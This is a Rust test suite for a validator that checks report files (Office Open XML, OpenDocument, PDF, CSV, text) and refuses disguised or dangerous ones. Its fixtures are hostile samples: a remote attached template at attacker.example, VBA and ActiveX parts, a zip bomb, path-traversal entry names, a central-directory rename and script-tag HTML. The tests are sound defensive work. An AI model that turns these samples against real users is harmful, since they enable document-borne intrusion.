//! Java's `ReportOutputCheckTest`, case for case: each type's minimal real file passes, each disguise is refused
//! with words saying why. The fixtures are `ReportOutputFixtures`', written with this crate's `DocumentZip`.

use super::*;
use crate::checklists::document_zip::{Entry, write};
use crate::report_plugins::MAX_OUTPUT_BYTES;

const XLSX_MAIN: &str =
    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml";
const XLSM_MAIN: &str = "application/vnd.ms-excel.sheet.macroEnabled.main+xml";
const DOCX_MAIN: &str =
    "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml";
const PPTX_MAIN: &str =
    "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml";
const OFFICE_DOCUMENT: &str =
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument";

type Parts = Vec<(String, Vec<u8>, bool)>;

fn part(parts: &mut Parts, name: &str, text: &str) {
    put(parts, name, text.as_bytes().to_vec(), false);
}

/// `LinkedHashMap.put`: replaced in place, or appended.
fn put(parts: &mut Parts, name: &str, bytes: Vec<u8>, stored: bool) {
    match parts.iter_mut().find(|(n, _, _)| n == name) {
        Some(existing) => *existing = (name.to_owned(), bytes, stored),
        None => parts.push((name.to_owned(), bytes, stored)),
    }
}

fn remove(parts: &mut Parts, name: &str) -> (String, Vec<u8>, bool) {
    let at = parts.iter().position(|(n, _, _)| n == name).expect("part");
    parts.remove(at)
}

fn zip(parts: &Parts) -> Vec<u8> {
    write(
        &parts
            .iter()
            .map(|(name, bytes, stored)| Entry {
                name: name.clone(),
                bytes: bytes.clone(),
                stored: *stored,
                directory: false,
                deflated: None,
            })
            .collect::<Vec<_>>(),
    )
}

fn content_types(main_part: &str, main_type: &str, more: &str) -> String {
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"><Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/><Default Extension=\"xml\" ContentType=\"application/xml\"/><Override PartName=\"/{main_part}\" ContentType=\"{main_type}\"/>{more}</Types>"
    )
}

fn relationships(inner: &str) -> String {
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">{inner}</Relationships>"
    )
}

fn relationship(id: &str, kind: &str, target: &str) -> String {
    format!("<Relationship Id=\"{id}\" Type=\"{kind}\" Target=\"{target}\"/>")
}

fn workbook_parts(main_type: &str) -> Parts {
    let mut parts = Parts::new();
    part(
        &mut parts,
        "[Content_Types].xml",
        &content_types(
            "xl/workbook.xml",
            main_type,
            "<Override PartName=\"/xl/worksheets/sheet1.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml\"/>",
        ),
    );
    part(
        &mut parts,
        "_rels/.rels",
        &relationships(&relationship("rId1", OFFICE_DOCUMENT, "xl/workbook.xml")),
    );
    part(
        &mut parts,
        "xl/workbook.xml",
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><workbook xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\" xmlns:r=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships\"><sheets><sheet name=\"Summary\" sheetId=\"1\" r:id=\"rId1\"/></sheets></workbook>",
    );
    part(
        &mut parts,
        "xl/_rels/workbook.xml.rels",
        &relationships(&relationship(
            "rId1",
            "http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet",
            "worksheets/sheet1.xml",
        )),
    );
    part(
        &mut parts,
        "xl/worksheets/sheet1.xml",
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><worksheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><sheetData><row r=\"1\"><c r=\"A1\" t=\"inlineStr\"><is><t>Checkout</t></is></c></row></sheetData></worksheet>",
    );
    parts
}

fn xlsx() -> Vec<u8> {
    zip(&workbook_parts(XLSX_MAIN))
}

fn docx() -> Vec<u8> {
    let mut parts = Parts::new();
    part(
        &mut parts,
        "[Content_Types].xml",
        &content_types("word/document.xml", DOCX_MAIN, ""),
    );
    part(
        &mut parts,
        "_rels/.rels",
        &relationships(&relationship("rId1", OFFICE_DOCUMENT, "word/document.xml")),
    );
    part(
        &mut parts,
        "word/document.xml",
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>Checkout</w:t></w:r></w:p></w:body></w:document>",
    );
    zip(&parts)
}

fn pptx() -> Vec<u8> {
    let mut parts = Parts::new();
    part(
        &mut parts,
        "[Content_Types].xml",
        &content_types("ppt/presentation.xml", PPTX_MAIN, ""),
    );
    part(
        &mut parts,
        "_rels/.rels",
        &relationships(&relationship(
            "rId1",
            OFFICE_DOCUMENT,
            "/ppt/presentation.xml",
        )),
    );
    part(
        &mut parts,
        "ppt/presentation.xml",
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?><p:presentation xmlns:p=\"http://schemas.openxmlformats.org/presentationml/2006/main\"/>",
    );
    zip(&parts)
}

fn open_document_parts(mimetype: &str) -> Parts {
    let mut parts = Parts::new();
    put(&mut parts, "mimetype", mimetype.as_bytes().to_vec(), true);
    part(
        &mut parts,
        "content.xml",
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?><office:document-content xmlns:office=\"urn:oasis:names:tc:opendocument:xmlns:office:1.0\" office:version=\"1.3\"><office:body/></office:document-content>",
    );
    part(
        &mut parts,
        "META-INF/manifest.xml",
        &format!(
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?><manifest:manifest xmlns:manifest=\"urn:oasis:names:tc:opendocument:xmlns:manifest:1.0\" manifest:version=\"1.3\"><manifest:file-entry manifest:full-path=\"/\" manifest:media-type=\"{mimetype}\"/><manifest:file-entry manifest:full-path=\"content.xml\" manifest:media-type=\"text/xml\"/></manifest:manifest>"
        ),
    );
    parts
}

fn pdf() -> Vec<u8> {
    let objects = [
        "<< /Type /Catalog /Pages 2 0 R >>",
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>",
    ];
    let mut pdf = String::from("%PDF-1.7\n");
    let mut offsets = Vec::new();
    for (i, object) in objects.iter().enumerate() {
        offsets.push(pdf.len());
        pdf.push_str(&format!("{} 0 obj\n{object}\nendobj\n", i + 1));
    }
    let xref = pdf.len();
    pdf.push_str(&format!(
        "xref\n0 {}\n0000000000 65535 f \n",
        objects.len() + 1
    ));
    for offset in offsets {
        pdf.push_str(&format!("{offset:010} 00000 n \n"));
    }
    pdf.push_str(&format!(
        "trailer\n<< /Size {} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n",
        objects.len() + 1
    ));
    pdf.into_bytes()
}

fn minimal(media_type: ReportMediaType) -> Vec<u8> {
    match media_type {
        ReportMediaType::Xlsx => xlsx(),
        ReportMediaType::Docx => docx(),
        ReportMediaType::Pptx => pptx(),
        ReportMediaType::Ods | ReportMediaType::Odt => {
            zip(&open_document_parts(media_type.wire_name()))
        }
        ReportMediaType::Pdf => pdf(),
        ReportMediaType::Csv => "target,severity,count\nCheckout,critical,2\nCafé — façade,low,1\n"
            .as_bytes()
            .to_vec(),
        ReportMediaType::Text => b"Checkout: 2 critical.\n".to_vec(),
    }
}

fn refused(media_type: ReportMediaType, output: &[u8]) -> String {
    match check(media_type, output, MAX_OUTPUT_BYTES) {
        Verdict::Refused(why) => {
            assert!(
                why.starts_with(&format!(
                    "The output is not the {} its manifest declares: ",
                    media_type.wire_name()
                )),
                "{why}"
            );
            why
        }
        Verdict::Accepted => panic!("accepted as {}", media_type.wire_name()),
    }
}

fn accepted(media_type: ReportMediaType, output: &[u8]) {
    assert_eq!(
        check(media_type, output, MAX_OUTPUT_BYTES),
        Verdict::Accepted
    );
}

#[test]
fn each_type_s_minimal_file_is_accepted_and_its_size_bounded() {
    for media_type in ReportMediaType::ALL {
        let file = minimal(*media_type);
        accepted(*media_type, &file);
        assert!(refused(*media_type, &[]).contains("empty"));
        let short = i64::try_from(file.len()).expect("length") - 1;
        assert!(matches!(
            check(*media_type, &file, short),
            Verdict::Refused(why) if why.contains("over the manifest's ceiling")
        ));
    }
}

#[test]
fn office_open_xml_refuses_code_and_other_types() {
    let mut vba = workbook_parts(XLSX_MAIN);
    put(&mut vba, "xl/vbaProject.bin", vec![1, 2, 3], false);
    assert!(refused(ReportMediaType::Xlsx, &zip(&vba)).contains("VBA project"));

    let mut macro_type = workbook_parts(XLSX_MAIN);
    part(
        &mut macro_type,
        "[Content_Types].xml",
        &content_types(
            "xl/workbook.xml",
            XLSX_MAIN,
            "<Override PartName=\"/xl/project.data\" ContentType=\"application/vnd.ms-office.vbaProject\"/>",
        ),
    );
    put(&mut macro_type, "xl/project.data", vec![1, 2, 3], false);
    assert!(refused(ReportMediaType::Xlsx, &zip(&macro_type)).contains("vnd.ms-office.vbaProject"));

    let mut active_x = workbook_parts(XLSX_MAIN);
    part(
        &mut active_x,
        "[Content_Types].xml",
        &content_types(
            "xl/workbook.xml",
            XLSX_MAIN,
            "<Default Extension=\"ax\" ContentType=\"application/vnd.ms-office.activeX+xml\"/>",
        ),
    );
    assert!(refused(ReportMediaType::Xlsx, &zip(&active_x)).contains("activeX"));

    assert!(
        refused(ReportMediaType::Xlsx, &zip(&workbook_parts(XLSM_MAIN))).contains("macroEnabled"),
        "an .xlsm renamed, by its main part's type"
    );
    let another = refused(ReportMediaType::Xlsx, &docx());
    assert!(another.contains("its main part is of type") && another.contains(DOCX_MAIN));
    assert!(refused(ReportMediaType::Docx, &pptx()).contains("its main part is of type"));
    assert!(refused(ReportMediaType::Pptx, &xlsx()).contains("its main part is of type"));
}

#[test]
fn an_incomplete_package_is_no_document() {
    let mut no_types = workbook_parts(XLSX_MAIN);
    remove(&mut no_types, "[Content_Types].xml");
    assert!(refused(ReportMediaType::Xlsx, &zip(&no_types)).contains("[Content_Types].xml"));
    let mut no_main = workbook_parts(XLSX_MAIN);
    remove(&mut no_main, "xl/workbook.xml");
    assert!(refused(ReportMediaType::Xlsx, &zip(&no_main)).contains("is not in the package"));
    let mut no_root = workbook_parts(XLSX_MAIN);
    part(&mut no_root, "_rels/.rels", &relationships(""));
    assert!(refused(ReportMediaType::Xlsx, &zip(&no_root)).contains("names no main part"));
}

#[test]
fn an_attached_template_is_refused_and_a_hyperlink_is_a_link() {
    let mut template = workbook_parts(XLSX_MAIN);
    part(
        &mut template,
        "xl/_rels/workbook.xml.rels",
        &relationships(&format!(
            "{}<Relationship Id=\"rId9\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"https://attacker.example/t.dotm\" TargetMode=\"External\"/>",
            relationship(
                "rId1",
                "http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet",
                "worksheets/sheet1.xml"
            )
        )),
    );
    assert!(
        refused(ReportMediaType::Xlsx, &zip(&template)).contains("https://attacker.example/t.dotm")
    );
    let mut link = workbook_parts(XLSX_MAIN);
    part(
        &mut link,
        "xl/worksheets/_rels/sheet1.xml.rels",
        &relationships(
            "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\" Target=\"https://nvd.nist.gov/vuln/detail/CVE-2024-3094\" TargetMode=\"External\"/>",
        ),
    );
    accepted(ReportMediaType::Xlsx, &zip(&link));
}

#[test]
fn a_legacy_binary_file_is_refused_before_it_is_read_as_a_zip() {
    let mut xls = vec![0_u8; 512];
    xls[..8].copy_from_slice(&COMPOUND_FILE);
    assert!(refused(ReportMediaType::Xlsx, &xls).contains("legacy binary Office"));
    assert!(refused(ReportMediaType::Docx, &pdf()).contains("not a zip"));
}

#[test]
fn the_zip_guards() {
    let mut bomb = workbook_parts(XLSX_MAIN);
    put(
        &mut bomb,
        "xl/media/padding.bin",
        vec![0; 8 * 1024 * 1024],
        false,
    );
    let bomb = zip(&bomb);
    assert!(
        bomb.len() < 64 * 1024,
        "eight MiB of zeros deflate to a few KiB"
    );
    assert!(refused(ReportMediaType::Xlsx, &bomb).contains("as a zip bomb does"));

    let limits = |max_entries, max_entry_bytes, max_inflated_bytes| ZipLimits {
        max_entries,
        max_entry_bytes,
        max_inflated_bytes,
        max_ratio: 100,
        ratio_grace_bytes: 1 << 10,
    };
    let why = |limits| match check_within(ReportMediaType::Xlsx, &xlsx(), MAX_OUTPUT_BYTES, limits)
    {
        Verdict::Refused(why) => why,
        Verdict::Accepted => String::new(),
    };
    assert!(why(limits(4, 1 << 20, 1 << 20)).contains("more than 4 entries"));
    assert!(why(limits(100, 200, 1 << 20)).contains("inflates past 200 bytes"));
    assert!(why(limits(100, 1 << 20, 900)).contains("its zip inflates past 900 bytes"));

    for name in [
        "../evil.xml",
        "/etc/evil.xml",
        "xl\\evil.xml",
        "C:/evil.xml",
        "xl/../../evil.xml",
    ] {
        let mut parts = workbook_parts(XLSX_MAIN);
        part(&mut parts, name, "<x/>");
        assert!(
            refused(ReportMediaType::Xlsx, &zip(&parts)).contains("outside the archive"),
            "{name}"
        );
    }
    let mut twice = workbook_parts(XLSX_MAIN);
    part(&mut twice, "XL/Workbook.xml", "<x/>");
    assert!(refused(ReportMediaType::Xlsx, &zip(&twice)).contains("twice"));

    let mut by_name = workbook_parts(XLSX_MAIN);
    part(&mut by_name, "xl/embeddings/Book1.xlsm", "x");
    assert!(refused(ReportMediaType::Xlsx, &zip(&by_name)).contains("archive inside the document"));
    let mut by_bytes = workbook_parts(XLSX_MAIN);
    put(&mut by_bytes, "xl/media/image1.png", xlsx(), false);
    assert!(
        refused(ReportMediaType::Xlsx, &zip(&by_bytes)).contains("archive inside the document")
    );

    let longer = [xlsx(), vec![0; 16]].concat();
    assert!(refused(ReportMediaType::Xlsx, &longer).contains("end-of-directory"));
}

#[test]
fn a_central_directory_naming_another_part_is_refused() {
    let mut parts = workbook_parts(XLSX_MAIN);
    part(&mut parts, "xl/media/aaaaaaaaaaaa.bin", "benign");
    let mut file = zip(&parts);
    let name = b"xl/media/aaaaaaaaaaaa.bin";
    let found: Vec<usize> = file
        .windows(name.len())
        .enumerate()
        .filter(|(_, w)| *w == name)
        .map(|(at, _)| at)
        .collect();
    assert_eq!(found.len(), 2, "the local header's, then the directory's");
    // Renamed in the central directory alone.
    let renamed = b"xl/media/vbaProject.binxx";
    file[found[1]..found[1] + renamed.len()].copy_from_slice(renamed);
    assert!(refused(ReportMediaType::Xlsx, &file).contains("central directory"));
}

#[test]
fn open_document_s_mimetype_comes_first_stored_and_exact() {
    let ods = ReportMediaType::Ods.wire_name();
    let mut last = open_document_parts(ods);
    let mimetype = remove(&mut last, "mimetype");
    last.push(mimetype);
    assert!(refused(ReportMediaType::Ods, &zip(&last)).contains("first entry"));

    let mut behind = vec![("Thumbnails/thumbnail.png".to_owned(), vec![1, 2, 3], true)];
    behind.extend(open_document_parts(ods));
    assert!(refused(ReportMediaType::Ods, &zip(&behind)).contains("first entry"));

    let mut deflated = open_document_parts(ods);
    put(&mut deflated, "mimetype", ods.as_bytes().to_vec(), false);
    assert!(refused(ReportMediaType::Ods, &zip(&deflated)).contains("stored uncompressed"));

    assert!(
        refused(ReportMediaType::Ods, &minimal(ReportMediaType::Odt)).contains("opendocument.text")
    );
    assert!(refused(ReportMediaType::Odt, &xlsx()).contains("first entry"));

    for library in ["Basic/Standard/Module1.xml", "Scripts/python/run.py"] {
        let mut parts = open_document_parts(ReportMediaType::Odt.wire_name());
        part(&mut parts, library, "<x/>");
        assert!(refused(ReportMediaType::Odt, &zip(&parts)).contains("macro or script library"));
    }
}

#[test]
fn a_pdf_starts_and_ends_as_one() {
    let file = pdf();
    assert!(refused(ReportMediaType::Pdf, &file[..file.len() - 8]).contains("%%EOF"));
    let padded = [file.clone(), vec![b' '; 1025]].concat();
    assert!(refused(ReportMediaType::Pdf, &padded).contains("%%EOF"));
    accepted(ReportMediaType::Pdf, &[file, vec![b' '; 1000]].concat());
    assert!(refused(ReportMediaType::Pdf, b"%PDF-3.0\n%%EOF\n").contains("%PDF-1."));
    assert!(refused(ReportMediaType::Pdf, &xlsx()).contains("%PDF-1."));
    accepted(ReportMediaType::Pdf, b"%PDF-2.0\n%%EOF");
}

#[test]
fn text_is_utf8_without_nul_and_never_a_page() {
    assert!(refused(ReportMediaType::Csv, b"Caf\xe9,1\n").contains("not valid UTF-8"));
    assert!(refused(ReportMediaType::Text, &[b'a', 0xC3]).contains("not valid UTF-8"));
    assert!(refused(ReportMediaType::Csv, &[b'a', b',', 0, b'\n']).contains("NUL"));
    for page in [
        "<!DOCTYPE html><html><body>x</body></html>",
        "<html>\n<script>alert(1)</script>",
        "\u{FEFF} \n\t<SCRIPT>alert(1)</SCRIPT>",
        "<!-- --><b>x</b>",
        "<?xml version=\"1.0\"?><svg/>",
        "<a href=\"x\">click</a>",
        "<p>x</p>",
    ] {
        assert!(
            refused(ReportMediaType::Csv, page.as_bytes()).contains("HTML"),
            "{page}"
        );
    }
    assert_eq!(
        sniffed_as_markup("\u{FEFF} \n\t<SCRIPT>alert(1)</SCRIPT>"),
        Some("\"<SCRIPT\"".to_owned()),
        "quoted as the text spells it"
    );
    for text in [
        "a<b,c\n",
        "<abbr,count\n1,2\n",
        "<= 5,low\n",
        "<pre-release>,x\n",
    ] {
        accepted(ReportMediaType::Csv, text.as_bytes());
    }
    assert!(
        refused(ReportMediaType::Ods, b"{x=1}")
            .contains("application/vnd.oasis.opendocument.spreadsheet")
    );
}
